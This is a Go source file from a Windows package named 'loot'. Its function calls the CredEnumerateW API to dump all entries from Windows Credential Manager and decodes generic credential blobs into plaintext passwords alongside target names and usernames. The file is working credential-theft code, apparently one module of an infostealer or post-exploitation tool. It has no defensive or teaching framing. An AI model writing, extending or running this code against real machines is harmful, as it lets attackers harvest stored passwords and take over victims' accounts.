//go:build windows

package loot

import (
	"fmt"
	"unsafe"

	"golang.org/x/sys/windows"
)

var (
	advapi32           = windows.NewLazySystemDLL("advapi32.dll")
	procCredEnumerateW = advapi32.NewProc("CredEnumerateW")
	procCredFree       = advapi32.NewProc("CredFree")
)

// winCredential mirrors a subset of the Windows CREDENTIAL structure.
type winCredential struct {
	Flags              uint32
	Type               uint32
	TargetName         *uint16
	Comment            *uint16
	LastWritten        windows.Filetime
	CredentialBlobSize uint32
	CredentialBlob     *byte
	Persist            uint32
	AttributeCount     uint32
	Attributes         uintptr
	TargetAlias        *uint16
	UserName           *uint16
}

// LootCredMan enumerates credentials from Windows Credential Manager.
func LootCredMan() ([]Credential, error) {
	var count uint32
	var credentials **winCredential

	r, _, err := procCredEnumerateW.Call(
		0,
		0,
		uintptr(unsafe.Pointer(&count)),
		uintptr(unsafe.Pointer(&credentials)),
	)
	if r == 0 {
		if err == windows.ERROR_NOT_FOUND {
			return nil, nil
		}
		return nil, fmt.Errorf("CredEnumerateW: %w", err)
	}
	defer procCredFree.Call(uintptr(unsafe.Pointer(credentials)))

	credSlice := unsafe.Slice(credentials, count)
	var creds []Credential
	for _, c := range credSlice {
		if c == nil {
			continue
		}
		target := windows.UTF16PtrToString(c.TargetName)
		username := windows.UTF16PtrToString(c.UserName)

		var password string
		if c.CredentialBlobSize > 0 && c.CredentialBlob != nil {
			if c.Type == 1 { // CRED_TYPE_GENERIC
				n := c.CredentialBlobSize / 2
				u16 := unsafe.Slice((*uint16)(unsafe.Pointer(c.CredentialBlob)), n)
				password = windows.UTF16ToString(u16)
			} else {
				password = fmt.Sprintf("<binary blob %d bytes>", c.CredentialBlobSize)
			}
		}

		creds = append(creds, Credential{
			Source:   "CredMan",
			URL:      target,
			Username: username,
			Password: password,
		})
	}
	return creds, nil
}
